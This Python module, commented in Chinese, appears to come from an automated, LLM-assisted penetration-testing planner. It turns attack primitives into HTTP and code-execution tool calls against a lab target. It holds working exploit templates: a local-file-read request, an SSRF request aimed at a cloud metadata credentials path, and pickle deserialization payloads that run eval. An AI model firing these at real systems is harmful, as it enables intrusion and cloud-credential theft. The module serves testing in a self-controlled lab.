"""实现器（Realizer）：把原语变成真实请求（ADR-001 "落地"环节）。

分工（模型 C）：
- **搜索**决定"做哪个原语"（确定性）；
- **实现器**把原语 + 已绑定参数翻译成工具调用（模板化、可复现）；
- 没实现器的原语 → 降级为"提示 LLM"，不硬编码。

每个实现器同时给出 **control（对照）** 的构造方式：ADR-005 要求
"没有对照只能算候选"，所以对照是参数的一部分，不是可选项。
"""
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Callable
from urllib.parse import quote

from app.planner.graph import Fact

# 实验室默认元数据地址（真实环境由 Engagement 决定；这里给自控靶场用）
DEFAULT_METADATA_URL = "http://127.0.0.1:8080/latest/meta-data/iam/security-credentials/lab-role"


@dataclass
class Realization:
    primitive: str
    tool: str
    args: dict
    control_args: dict = field(default_factory=dict)
    signal: dict = field(default_factory=dict)
    bind: dict = field(default_factory=dict)   # 成功后要落的事实参数

    def as_dict(self) -> dict:
        return {
            "primitive": self.primitive,
            "tool": self.tool,
            "args": self.args,
            "control_args": self.control_args,
            "signal": self.signal,
            "bind": self.bind,
        }


def _base_of(facts: list[Fact], base_url: str) -> str:
    return (base_url or "").rstrip("/")


def _path_fact(facts: list[Fact]) -> str:
    for fact in facts:
        if fact.predicate == "has_secret":
            return "secret.txt"
    return "secret.txt"


def _read_file(facts: list[Fact], base_url: str) -> Realization:
    """LFI：/api/download?name=<相对路径>；对照用不存在的文件名。"""
    path = _path_fact(facts)
    return Realization(
        primitive="http.read_file",
        tool="http_request",
        args={"method": "GET",
              "url": f"{_base_of(facts, base_url)}/api/download?name={quote(path)}"},
        control_args={"method": "GET",
                      "url": f"{_base_of(facts, base_url)}/api/download?name=no-such-file"},
        signal={"kind": "body_regex", "pattern": r"[A-Z_]{4,}=.+"},
        bind={"path": f"/srv/lab-files/{path}"},
    )


def _cloud_metadata(facts: list[Fact], base_url: str) -> Realization:
    """SSRF → 元数据：/api/fetch?url=<imds>；对照用不可达地址。"""
    base = _base_of(facts, base_url)
    probe_url = base + "/api/fetch?url=" + quote(DEFAULT_METADATA_URL, safe="")
    control_url = base + "/api/fetch?url=" + quote("http://127.0.0.1:9/none", safe="")
    return Realization(
        primitive="cloud.metadata",
        tool="http_request",
        args={"method": "GET", "url": probe_url},
        control_args={"method": "GET", "url": control_url},
        signal={"kind": "body_regex", "pattern": r"AccessKeyId|SecretAccessKey"},
        bind={"provider": "aws", "principal": "lab-role", "kind": "cloud"},
    )


def _cmd_exec(facts: list[Fact], base_url: str) -> Realization:
    """反序列化 RCE：POST /api/deserialize（pickle 载荷由调用方注入）。"""
    return Realization(
        primitive="cmd.exec",
        tool="execute_code",
        args={"language": "python", "code": _deser_probe_code()},
        control_args={"language": "python", "code": "print('benign-control')"},
        signal={"kind": "body_regex", "pattern": r"42"},
        bind={"user": "lab"},
    )


def _deser_probe_code() -> str:
    return (
        "import base64, json, pickle, urllib.request\n"
        "class E:\n"
        "    def __reduce__(self):\n"
        "        return (eval, ('6*7',))\n"
        "payload = base64.b64encode(pickle.dumps(E()))\n"
        "req = urllib.request.Request('http://sx-lab-web:8080/api/deserialize', data=payload, method='POST')\n"
        "print(urllib.request.urlopen(req, timeout=5).read().decode())\n"
    )


def _deser_python(facts: list[Fact], base_url: str) -> Realization:
    """Python pickle 反序列化 → RCE：POST /api/deserialize（base64 载荷）。"""
    import base64
    import pickle

    class _Eval:
        def __reduce__(self):
            return (eval, ("6*7",))

    probe = base64.b64encode(pickle.dumps(_Eval())).decode()
    control = base64.b64encode(pickle.dumps("benign-control")).decode()
    return Realization(
        primitive="python.pickle",
        tool="http_request",
        args={"method": "POST",
              "url": f"{_base_of(facts, base_url)}/api/deserialize",
              "body": probe,
              "headers": {"Content-Type": "application/octet-stream"}},
        control_args={"method": "POST",
                      "url": f"{_base_of(facts, base_url)}/api/deserialize",
                      "body": control,
                      "headers": {"Content-Type": "application/octet-stream"}},
        signal={"kind": "body_regex", "pattern": r'"result":\s*"?42"?'},
        bind={"user": "lab"},
    )


#: 原语 → 实现器。没有条目的原语走"提示 LLM"降级路径。
REALIZERS: dict[str, Callable[[list[Fact], str], Realization]] = {
    "http.read_file": _read_file,
    "cloud.metadata": _cloud_metadata,
    "cmd.exec": _cmd_exec,
    "python.pickle": _deser_python,
}


def realize(primitive: str, facts: list[Fact], base_url: str) -> Realization | None:
    fn = REALIZERS.get(primitive)
    if fn is None:
        return None
    try:
        return fn(facts, base_url)
    except Exception:  # noqa: BLE001
        return None


def has_realizer(primitive: str) -> bool:
    return primitive in REALIZERS
